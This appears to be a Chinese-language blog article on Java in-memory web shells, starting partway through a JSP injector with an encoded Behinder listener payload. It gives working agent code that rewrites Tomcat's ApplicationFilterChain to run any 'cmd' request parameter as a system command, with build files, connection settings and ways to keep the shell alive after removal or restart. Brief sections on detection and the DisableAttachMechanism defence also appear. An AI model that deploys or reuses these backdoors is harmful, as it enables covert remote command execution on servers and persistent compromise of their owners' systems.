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";
        byte[] bytecode = null;
        try {
            Class base64Clz = classLoader.loadClass("java.util.Base64");
            Class decoderClz = classLoader.loadClass("java.util.Base64$Decoder");
            Object decoder = base64Clz.getMethod("getDecoder").invoke(base64Clz);
            bytecode = (byte[]) decoderClz.getMethod("decode", String.class).invoke(decoder, bytecodeBase64);
        } catch (ClassNotFoundException ee) {
            Class datatypeConverterClz = classLoader.loadClass("javax.xml.bind.DatatypeConverter");
            bytecode = (byte[]) datatypeConverterClz.getMethod("parseBase64Binary", String.class).invoke(datatypeConverterClz, bytecodeBase64);
        }
        Class clazz = (Class)defineClass.invoke(classLoader,bytecode,0,bytecode.length);
        clazz.newInstance();
    }
%>
```

访问后成功添加

​

![](./images/03.webp)

​

相关配置

```
[>] Behinder Tomcat Listener JSP

[+] 基础信息:

密码: Aoxpcply
请求路径: /*
请求头: Referer: Jlwvndc
脚本类型: JSP
内存马类名: org.junit.ServletRequestFezjListener
注入器类名: org.apache.commons.lang.n.ThreadUtil
```

成功连接

​

![](./images/04.webp)

​

### Spring类型内存马

基于spring框架处理组件的内存马，通常包括Controller型，Interceptor型

### Java Agent内存马

以java agent形式存在的内存马

agent内存马通常难以查杀的点在于不新增一个组件，而是在原有的组件上去修改字节码，改变程序执行逻辑，同时直接从反射获取的字节码将会是修改之前的，而不是修改之后的字节码

#### agent的两种类型

包括premain-agent和agentmain-agent

一个用于静态加载一个用于动态加载

静态加载的含义是在 JVM 启动时，主程序运行之前通过命令行参数 `-javaagent:agent.jar`​加载

动态加载通过 `Java Attach API`​ 在JVM 运行时动态附加到目标进程

#### agent内存马的编写测试

这里需要三个类，一个agentmain实现，一个修改的具体的类，一个attach jvm的类

之前在javassist修改类时通常是直接修改，但实际上，要修改一个jvm内已经存在的类，需要调用通过Instrumentation

agentmain实现

```java
package org.example;

import java.lang.instrument.Instrumentation;

public class DynamicAgent {
    // 动态加载时调用
    public static void agentmain(String agentArgs, Instrumentation inst) {
        System.out.println("[Agent] Dynamically attached!");

        // 添加我们的类转换器
        inst.addTransformer(new MyClassTransformer(), true);

        // 获取所有已加载的类
        Class<?>[] loadedClasses = inst.getAllLoadedClasses();
        for (Class<?> clazz : loadedClasses) {
            // 查找目标类
            if (clazz.getName().equals("com.example.target.TargetClass")) {
                try {
                    System.out.println("[Agent] Retransforming class: " + clazz.getName());
                    // 重新转换类
                    inst.retransformClasses(clazz);
                } catch (Exception e) {
                    System.err.println("[Agent] Failed to retransform: " + e);
                }
            }
        }
    }
}
```

注入类实现

```java
package org.example;

import com.sun.tools.attach.*;

import java.io.IOException;
import java.util.List;

public class Inject_Agent {
    public static void main(String[] args) throws IOException, AttachNotSupportedException, AgentLoadException, AgentInitializationException, AttachNotSupportedException, AgentLoadException, AgentInitializationException, AgentLoadException, AgentInitializationException, AttachNotSupportedException, AgentLoadException, AgentInitializationException, AgentLoadException, AgentInitializationException, AgentLoadException, AgentInitializationException, AgentLoadException, AgentInitializationException {
        //调用VirtualMachine.list()获取正在运行的JVM列表
        List<VirtualMachineDescriptor> list = VirtualMachine.list();
        for(VirtualMachineDescriptor vmd : list){
            System.out.println(vmd.displayName());
            //遍历每一个正在运行的JVM，如果JVM名称为Sleep_Hello则连接该JVM并加载特定Agent
            if(vmd.displayName().contains("JavaAgentSpringBootApplication")){

                //连接指定JVM
                VirtualMachine virtualMachine = VirtualMachine.attach(vmd.id());
                //加载Agent
                virtualMachine.loadAgent("E:\\java-agentmain-1.0-SNAPSHOT.jar");
                //断开JVM连接
                virtualMachine.detach();
            }

        }
    }
}
```

修改类实现

```java
package org.example;

import javassist.ClassClassPath;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtMethod;

import java.lang.instrument.ClassFileTransformer;
import java.lang.instrument.IllegalClassFormatException;
import java.security.ProtectionDomain;

public class MyClassTransformer implements ClassFileTransformer {
    @Override
    public byte[] transform(ClassLoader loader, String className, Class<?> classBeingRedefined, ProtectionDomain protectionDomain, byte[] classfileBuffer) throws IllegalClassFormatException {
        try {

            //获取CtClass 对象的容器 ClassPool
            ClassPool classPool = ClassPool.getDefault();

            //添加额外的类搜索路径
            if (classBeingRedefined != null) {
                ClassClassPath ccp = new ClassClassPath(classBeingRedefined);
                classPool.insertClassPath(ccp);
            }

            //获取目标类
            CtClass ctClass = classPool.get("org.apache.catalina.core.ApplicationFilterChain");

            //获取目标方法
            CtMethod ctMethod = ctClass.getDeclaredMethod("doFilter");

            //设置方法体
            String body = "{" +
                    "javax.servlet.http.HttpServletRequest request = $1\n;" +
                    "String cmd=request.getParameter(\"cmd\");\n" +
                    "if (cmd !=null){\n" +
                    "  Runtime.getRuntime().exec(cmd);\n" +
                    "  }"+
                    "}";
            ctMethod.setBody(body);

            //返回目标类字节码
            byte[] bytes = ctClass.toBytecode();
            return bytes;

        }catch (Exception e){
            e.printStackTrace();
        }
        return null;
    }
}
```

MANIFEST.MF

```c
Manifest-Version: 1.0
Agent-Class: com.example.agent.DynamicAgent
Can-Redefine-Classes: true
Can-Retransform-Classes: true
```

pom.xml

```xml
<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 http://maven.apache.org/xsd/maven-4.0.0.xsd">
    <modelVersion>4.0.0</modelVersion>

    <groupId>org.example</groupId>
    <artifactId>java-agentmain</artifactId>
    <version>1.0-SNAPSHOT</version>

    <properties>
        <maven.compiler.source>8</maven.compiler.source>
        <maven.compiler.target>8</maven.compiler.target>
    </properties>
    <dependencies>
        <dependency>
            <groupId>org.javassist</groupId>
            <artifactId>javassist</artifactId>
            <version>3.27.0-GA</version>
        </dependency>
        <dependency>
            <groupId>com.sun</groupId>
            <artifactId>tools</artifactId>
            <version>${java.version}</version>
            <scope>system</scope>
            <systemPath>${java.home}/../lib/tools.jar</systemPath>
        </dependency>
    </dependencies>
    <build>
        <plugins>
            <!-- 1. 配置 maven-jar-plugin 生成正确的 MANIFEST.MF -->
            <plugin>
                <groupId>org.apache.maven.plugins</groupId>
                <artifactId>maven-jar-plugin</artifactId>
                <version>3.2.0</version>
                <configuration>
                    <archive>
                        <manifestFile>src/main/resources/META-INF/MANIFEST.MF</manifestFile>
                        <!-- 或者直接在 pom 中指定 manifest 条目 -->
                        <manifest>
                            <addClasspath>true</addClasspath>
                        </manifest>
                        <manifestEntries>
                            <Agent-Class>com.example.agent.DynamicAgent</Agent-Class>
                            <Can-Redefine-Classes>true</Can-Redefine-Classes>
                            <Can-Retransform-Classes>true</Can-Retransform-Classes>
                            <Premain-Class>com.example.agent.DynamicAgent</Premain-Class> <!-- 可选 -->
                        </manifestEntries>
                    </archive>
                </configuration>
            </plugin>

            <!-- 2. 配置 maven-assembly-plugin 生成包含依赖的 fat jar (可选) -->
            <plugin>
                <groupId>org.apache.maven.plugins</groupId>
                <artifactId>maven-assembly-plugin</artifactId>
                <version>3.3.0</version>
                <configuration>
                    <descriptorRefs>
                        <descriptorRef>jar-with-dependencies</descriptorRef>
                    </descriptorRefs>
                    <archive>
                        <manifest>
                            <mainClass>com.example.agent.AgentAttacher</mainClass>
                        </manifest>
                    </archive>
                </configuration>
                <executions>
                    <execution>
                        <phase>package</phase>
                        <goals>
                            <goal>single</goal>
                        </goals>
                    </execution>
                </executions>
            </plugin>
        </plugins>
    </build>
</project>
```

最后先点clean再点package

​

![](./images/05.webp)

​

生成jar包

​

![](./images/06.webp)

​

#### **agent内存马的常用手段**

> 根据JavaEE规范，最先想到的点应该是javax/servlet/http/HttpServlet#service
>
> 其次是位于Filter链头部的org/apache/catalina/core/ApplicationFilterChain#doFilter
>
> 针对特殊框架可以做特殊处理，例如针对Spring的org/springframework/web/servlet/DispatcherServlet#doService
>
> 还有4ra1n师傅提出关于Tomcat自带Filter的修改：org/apache/tomcat/websocket/server/WsFilter#doFilter

#### 关于service，doget，dopost方法

这三个方法是 Java Servlet 中处理 HTTP 请求的核心方法，均属于 javax.servlet.http.HttpServlet 类。

- service()：总入口，分派请求到 doGet()/doPost()。
- doGet()：处理 读取数据 的请求（参数在URL）。
- doPost()：处理 修改数据 的请求（参数在Body）。
- 实际开发中：通常直接重写 doGet() 和 doPost()，而非 service()。

不过在内存马中也有会喜欢hook service方法的

#### 防御手段

jvm可以添加参数，禁止后续动态attach虚拟机

```
-XX:+DisableAttachMechanism
```

#### agent内存马查杀困难的原因

Agent内存马会通常调用Java Agent提供的redefineClass方法加入内存马

如果想检测，通过反射获取的类拿到的字节码并不是修改过的字节码，而是原始字节码，因此无法判断某个类是否合法

#### java agent修改字节码的方式

通过retransform

**redefineClass**

redefineClass 允许通过 Instrumentation API 直接修改已加载类的字节码，绕过 ClassFileTransformer 链。其本质是替换 JVM 内部维护的 Klass 结构（HotSpot 虚拟机中类的元数据结构），直接更新方法字节码、常量池等。

> 直接替换类定义：允许直接修改类的字节码（无需通过ClassFileTransformer），替换JVM中已加载的类。
>
> 绕过Transform机制：修改后的字节码不会触发后续的`ClassFileTransformer`​回调，因此检测工具无法通过Transform链捕获修改后的字节码。
>
> 持久性生效：修改后的类会立即生效，且后续任何尝试获取该类字节码的操作（如反射、Instrumentation API）都只能拿到原始字节码，而非修改后的版本。

**retransformClass**

通过Transform链修改：会触发所有已注册的ClassFileTransformer，允许对字节码进行链式处理。

可捕获修改后的字节码：检测工具可以通过注册自己的ClassFileTransformer，在Transform链中获取到修改后的字节码。

​

![](./images/07.webp)

​

#### 相关工具的检测特性

通过 Arthas、Javassist 无法检测 redefineClass 修改后的字节码

​

![](./images/08.webp)

​

可能可以检测的手段

​

![](./images/09.webp)

​

### 内存马的查杀

#### 基于文件是否落地

使用tomcat-memshell-scanner能成功根据无class文件进行判断，不过后续执行要创建对应的class文件的话应该还算比较好绕过

​

![](./images/10.webp)

​

#### 基于arthas内容分析

根据继承实现类黑名单，注解包名类名等黑名单来做，这部分可以使用阿里的java诊断工具arthas去分析

### 内存马的持久化手段

#### 被杀复原

在相关组件的destroy方法中加入再注册内存马的代码

另起一个线程用于循环检测内存马是否被杀，被杀时继续添加

#### 重启生效

须往本地写文件，可以利用addShutDownHook方法在JVM退出时写文件

写入依赖Jar中，例如catalina.jar中

修改Tomcat的Lib也是一种手段，在默认开启的WsFilter中的doFilter方法中修改代码
